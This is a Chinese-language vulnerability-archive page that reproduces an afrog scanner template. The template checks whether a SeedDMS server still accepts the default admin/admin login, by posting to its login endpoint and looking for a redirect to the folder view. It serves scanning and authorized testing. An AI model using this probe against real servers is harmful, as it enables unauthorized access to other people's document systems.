---
title: 'seeddms-default-password: SeedDMS Default Credential'
cve: ''
severity: 高危
type: ''
vendor: ''
product: SeedDMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/seeddms-default-password.yaml
biupoc_url: https://poc.biu.life/ti/tAN5JjlFTdQbX1FytcChnD_ufc2DiVWd9iV0ETfbgI7ZRynZYdKco97Ewf_aoLUAG04JyTmjVUHsevl0zPGvIBLoYtqOGA
references:
- https://s4e.io/tools/seeddms-default-login-scanner
- https://sourceforge.net/p/seeddms/discussion/general/thread/199d26ce/
- https://sourceforge.net/p/seeddms/discussion/general/thread/15c6c053/
- https://www.redhat.com/en/blog/install-seeddms
- https://www.seeddms.org/about/
- https://github.com/JustLikeIcarus/SeedDMS/blob/master/README.md
- https://thejsdeveloper.wordpress.com/2019/07/31/installation-of-seed-dms/
- https://www.ddosi.org/afrog/
- https://seeddms.dalescott.net/manual/settings.html
---

# seeddms-default-password: SeedDMS Default Credential

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tAN5JjlFTdQbX1FytcChnD_ufc2DiVWd9iV0ETfbgI7ZRynZYdKco97Ewf_aoLUAG04JyTmjVUHsevl0zPGvIBLoYtqOGA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SeedDMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="SeedDMS:-Sign-in"

## PoC

```yaml
id: seeddms-default-password

info:
  name: SeedDMS Default Credential
  author: alifathi-h1
  severity: high
  verified: true
  description: |-
    app="SeedDMS:-Sign-in"
  tags: default-login,seeddms
  created: 2023/10/30

rules:
  r0:
    request:
      method: POST
      path: /op/op.Login.php
      body: login=admin&pwd=admin&lang=
    expression: response.status == 302 && response.headers["location"].contains("/out/out.ViewFolder.php")
expression: r0()
```

独立文件：[`pocs/2025/2025_seeddms-default-password-seeddms-default-credential.yaml`](../../pocs/2025/2025_seeddms-default-password-seeddms-default-credential.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/seeddms-default-password.yaml
- https://s4e.io/tools/seeddms-default-login-scanner
- https://sourceforge.net/p/seeddms/discussion/general/thread/199d26ce/
- https://sourceforge.net/p/seeddms/discussion/general/thread/15c6c053/
- https://www.redhat.com/en/blog/install-seeddms
- https://www.seeddms.org/about/
- https://github.com/JustLikeIcarus/SeedDMS/blob/master/README.md
- https://thejsdeveloper.wordpress.com/2019/07/31/installation-of-seed-dms/
- https://www.ddosi.org/afrog/
- https://seeddms.dalescott.net/manual/settings.html
